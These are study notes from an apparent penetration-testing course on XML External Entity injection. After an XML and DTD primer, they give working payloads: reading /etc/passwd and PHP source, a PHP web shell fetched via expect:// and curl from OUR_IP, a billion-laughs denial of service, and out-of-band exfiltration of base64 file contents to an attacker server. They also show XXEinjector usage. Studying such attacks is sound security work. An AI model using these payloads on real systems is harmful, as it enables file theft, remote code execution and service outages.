# Intro to XXE

```ad-tldr
XML External Entity (XXE) Injection occur when XML data is taken from a user-controlled input without properly sanitizing or safely parsing it, which may allow us to use XML features to perform malicious actions.
```

# XML

Here we see a basic example of an XML document representing an e-mail document structure:

```xml
<?xml version="1.0" encoding="UTF-8"?> <email> <date>01-01-2022</date> <time>10:00 am UTC</time> <sender>john@inlanefreight.com</sender> <recipients> <to>HR@inlanefreight.com</to> <cc> <to>billing@inlanefreight.com</to> <to>payslips@inlanefreight.com</to> </cc> </recipients> <body> Hello, Kindly share with me the invoice for the payment made on January 1, 2022. Regards, John </body> </email>
```

| **Key**           | **Definition**                                                                                                    | **Example**                                  |
| ------------- | ------------------------------------------------------------------------------------------------------------- | ---------------------------------------- |
| `Tag`         | The keys of an XML document, usually wrapped with (`<`/`>`) characters.                                       | `<date>`                                 |
| `Entity`      | XML variables, usually wrapped with (`&`/`;`) characters.                                                     | `&lt;`                                   |
| `Element`     | The root element or any of its child elements, and its value is stored in between a start-tag and an end-tag. | `<date>01-01-2022</date>`                |
| `Attribute`   | Optional specifications for any element that are stored in the tags, which may be used by the XML parser.     | `version="1.0"`/`encoding="UTF-8"`       |
| `Declaration` | Usually the first line of an XML document, and defines the XML version and encoding to use when parsing it.   | `<?xml version="1.0" encoding="UTF-8"?>` |
Furthermore, some characters are used as part of an XML document structure, like `<`, `>`, `&`, or `"`. So, if we need to use them in an XML document, we should replace them with their corresponding entity references (e.g. `&lt;`, `&gt;`, `&amp;`, `&quot;`). Finally, we can write comments in XML documents between `<!--` and `-->`, similar to HTML documents.

## XML DTD

`XML Document Type Definition (DTD)` allows the validation of an XML document against a pre-defined document structure. The pre-defined document structure can be defined in the document itself or in an external file. The following is an example DTD for the XML document we saw earlier:

```xml
<!DOCTYPE email [
  <!ELEMENT email (date, time, sender, recipients, body)>
  <!ELEMENT recipients (to, cc?)>
  <!ELEMENT cc (to*)>
  <!ELEMENT date (#PCDATA)>
  <!ELEMENT time (#PCDATA)>
  <!ELEMENT sender (#PCDATA)>
  <!ELEMENT to  (#PCDATA)>
  <!ELEMENT body (#PCDATA)>
]>
```

As we can see above, the DTD is declaring the root `email` element with the `ELEMENT` type declaration and then denoting its child elements.

The above DTD can be placed within the XML document itself, right after the XML Declaration in the first line. Otherwise, it can be stored in an external file (e.g. `email.dtd`), and then referenced within the XML document with the `SYSTEM` keyword:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<! DOCTYPE email SYSTEM "email.dtd">
```

It is also possible to reference a DTD through a URL, as follows:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email SYSTEM "http://inlanefreight.com/email.dtd">
```

## XML Entities

We may also define custom entities (i.e. XML variables) in XML DTDs, to allow refactoring of variables and reduce repetitive data.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [
  <!ENTITY company "Inlane Freight">
]>
```

Once we define an entity, it can be referenced in an XML document between an ampersand `&` and a semi-colon `;` (e.g. `&company;`). Whenever an entity is referenced, it will be replaced with its value by the XML parser. Most interestingly, however, we can `reference External XML Entities` with the `SYSTEM` keyword, which is followed by the external entity's path, as follows:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [
  <!ENTITY company SYSTEM "http://localhost/company.txt">
  <!ENTITY signature SYSTEM "file:///var/www/html/signature.txt">
]>
```

---
# Local File Disclosure

Suppose we can define new entities and have them displayed on the web page. In that case, we should be able to define external entities and make them reference a local file, which, when displayed, show us the content of that file on the back-end server.

## Identifying

```ad-tldr
Find any webpage that accept an XML user input.

---

You can try to change the `Content-Type` of any request as well (e.g. From `json` to `xml`)

```

![[XXE - Identifying - 1.png]]

We can see from the request above that it's using XML to transfer data.

We can try to create an external entity and try to reference it in the request

![[XXE - Identify - 2.png]]

```xml
<!DOCTYPE email [
	<!ENTITY company "Inlane Freight">
]>
```

```ad-important
Some web applications may default to a JSON format in HTTP request, but may still accept other formats, including XML. So, even if a web app sends requests in a JSON format, we can try changing the `Content-Type` header to `application/xml`, and then convert the JSON data to XML with an [online tool](https://www.convertjson.com/json-to-xml.htm). If the web application does accept the request with XML data, then we may also test it against XXE vulnerabilities, which may reveal an unanticipated XXE vulnerability.
```

## Reading Sensitive Files

```xml
<!DOCTYPE email [
  <!ENTITY company SYSTEM "file:///etc/passwd">
]>
```

## Reading Source Code

```xml
<!DOCTYPE email [
  <!ENTITY company SYSTEM "php://filter/convert.base64-encode/resource=index.php">
]>
```

## Remote Code Execution with XXE

We may be able to gain code execution over the remote server. The methods could be techniques such us:
- Stealing `ssh` keys.
- Utilize a hash stealing method  in Windows-based web applications, by making a call to our server.

We may be able to execute commands on PHP-based web applications through the `PHP://expect` filter, this requires the PHP `expect` module to be installed and enabled.

```sh
echo '<?php system($_REQUEST["cmd"]);?>' > shell.php
```

```xml
<?xml version="1.0"?>
<!DOCTYPE email [
  <!ENTITY company SYSTEM "expect://curl$IFS-O$IFS'OUR_IP/shell.php'">
]>
<root>
<name></name>
<tel></tel>
<email>&company;</email>
<message></message>
</root>
```

```ad-warning
We replaced all spaces in the above XML code with `$IFS`, to avoid breaking the XML syntax. Furthermore, many other characters like `|`, `>`, and `{` may break the code, so we should avoid using them.
```

```ad-info
The expect module is not enabled/installed by default on modern PHP servers, so this attack may not always work. This is why XXE is usually used to disclose sensitive local files and source code, which may reveal additional vulnerabilities or ways to gain code execution.
```

## Other XXE Attacks
#### SSRF via XXE
We can enumerate local open ports and access their pages , among other restricted pages, through the XXE vulnerability.
#### DDoS via XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE email [
  <!ENTITY a0 "DOS" >
  <!ENTITY a1 "&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;">
  <!ENTITY a2 "&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;">
  <!ENTITY a3 "&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;">
  <!ENTITY a4 "&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;">
  <!ENTITY a5 "&a4;&a4;&a4;&a4;&a4;&a4;&a4;&a4;&a4;&a4;">
  <!ENTITY a6 "&a5;&a5;&a5;&a5;&a5;&a5;&a5;&a5;&a5;&a5;">
  <!ENTITY a7 "&a6;&a6;&a6;&a6;&a6;&a6;&a6;&a6;&a6;&a6;">
  <!ENTITY a8 "&a7;&a7;&a7;&a7;&a7;&a7;&a7;&a7;&a7;&a7;">
  <!ENTITY a9 "&a8;&a8;&a8;&a8;&a8;&a8;&a8;&a8;&a8;&a8;">        
  <!ENTITY a10 "&a9;&a9;&a9;&a9;&a9;&a9;&a9;&a9;&a9;&a9;">        
]>
<root>
<name></name>
<tel></tel>
<email>&a10;</email>
<message></message>
</root>
```

```ad-warning
This no longer works on modern web servers such as **Apache**, as they protect against entity self-reference.
```


---
# Advanced File Disclosure

## Advanced Exfiltration with CDATA

To output data that does not conform to the XML format, we can wrap the content of external file reference with a `CDATA` tag (e.g. `<![CDATA[ FILE_CONTENT ]]>`). This way, XML parser would consider this part raw data.

We should:
1. Define a `begin` internal entity with `<![CDATA[`
2. An `end` internal entity with `]]>`
3. Place our external entity file in between

```xml
<!DOCTYPE email [
  <!ENTITY begin "<![CDATA[">
  <!ENTITY file SYSTEM "file:///var/www/html/submitDetails.php">
  <!ENTITY end "]]>">
  <!ENTITY joined "&begin;&file;&end;">
]>
```

```ad-warning
We can't reference the `&joined;` entity because XML prevents **joining internal and external entities**.
```

To bypass the limitation, we can utilize **XML Parameter Entities**, a special type of entity that starts with a `%` character and can only be used within the DTD.

**Why do we use XML Parameter Entities?**

If we reference them from an external source (e.g. our own server), all of them would be considered as external and can be joined

```xml
<!ENTITY joined "%begin;%file;%end;">
```

```sh
echo '<!ENTITY joined "%begin;%file;%end;">' > xxe.dtd
python3 -m http.server 8000
```

Now, we can reference our external entity (`xxe.dtd`) and then print `&joined;` entity we defined.

```xml
<!DOCTYPE email [
  <!ENTITY % begin "<![CDATA["> <!-- prepend the beginning of the CDATA tag -->
  <!ENTITY % file SYSTEM "file:///var/www/html/submitDetails.php"> <!-- reference external file -->
  <!ENTITY % end "]]>"> <!-- append the end of the CDATA tag -->
  <!ENTITY % xxe SYSTEM "http://OUR_IP:8000/xxe.dtd"> <!-- reference our external DTD -->
  %xxe;
]>
...
<email>&joined;</email> <!-- reference the &joined; entity to print the file content -->
```

![[XXE - CDATA Advanced File Disclosure.png]]

## Error Based XXE

We may encounter a web application that might not write any output, so we cannot control any of the XML input entities to write its content. We would be **blind** to the XML output.

If the app displays runtime errors (e.g. PHP errors) and does not have exception handling for the XML input, we can use this flaw to read the output of the XXE exploit.

```xml
<!ENTITY % file SYSTEM "file:///etc/hosts">
<!ENTITY % error "<!ENTITY content SYSTEM '%nonExistingEntity;/%file;'>">
```

Now, we can call our external DTD script, and then reference the `error` entity, as follows:

```xml
<!DOCTYPE email [ 
  <!ENTITY % remote SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %remote;
  %error;
]>
```

---

# Blind Data Exfiltration

Now we will deal see how we can get the content of files in a completely blind situation, where we neither get the output of any of the XML entities nor do we get any errors displayed.

## Out-of-band Data Exfiltration

In previous attacks we also utilized an **out-of-band** attack since we hosted the DTD in our machine and made the web app connect to us. So, our **OOB** attack will be pretty similar, with one significant difference.

Instead of having the web application output our **file** entity to a specific XML entity, we will make the web app send a web request to our web server with the content of the file we are reading.

We will: *(1)* utilize a **Parameter Entity** for the content of the file we are reading while using **PHP filter** to base64 encode it. Then, we will *(2)* create another external parameter entity and reference it to our IP, and *(3)* place the **file** parameter value as part of the URL being requested over HTTP, as follows:

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % oob "<!ENTITY content SYSTEM 'http://OUR_IP:8000/?content=%file;'>">
```

Now, our payload will be similar to the one we used in **Error-Based Data Exfiltration**:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [ 
  <!ENTITY % remote SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %remote;
  %oob;
]>
<root>&content;</root>
```

![[OOB XXE.png]]

We can use the following script to automatically detect the encoded file content and decode it and output it to the terminal:

```php
<?php
if(isset($_GET['content'])){
    error_log("\n\n" . base64_decode($_GET['content']));
}
?>
```

```ad-info
In addition to storing our base64 encoded data as a parameter to our URL, we may utilize `DNS OOB Exfiltration` by placing the encoded data as a sub-domain for our URL (e.g. `ENCODEDTEXT.our.website.com`), and then use a tool like `tcpdump` to capture any incoming traffic and decode the sub-domain string to get the data. Granted, this method is more advanced and requires more effort to exfiltrate data through.
```

## Automated OOB Exfiltration

We can automate the process of exploitation using [XXEinjector](https://github.com/enjoiz/XXEinjector). This tool includes techniques such as: Basic XXE, CDATA, Source Exfiltration, Error-Based XXE, and Blind OOB XXE.

```sh
git clone https://github.com/enjoiz/XXEinjector.git
```

Copy the request, write `XXEINJECT` in the right position:

```
POST /blind/submitDetails.php HTTP/1.1
Host: 10.129.201.94
Content-Length: 169
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)
Content-Type: text/plain;charset=UTF-8
Accept: */*
Origin: http://10.129.201.94
Referer: http://10.129.201.94/blind/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
Connection: close

<?xml version="1.0" encoding="UTF-8"?>
XXEINJECT
```

```sh
ruby XXEinjector.rb --host=[tun0 IP] --httpport=8000 --file=/tmp/xxe.req --path=/etc/passwd --oob=http --phpfilte
```

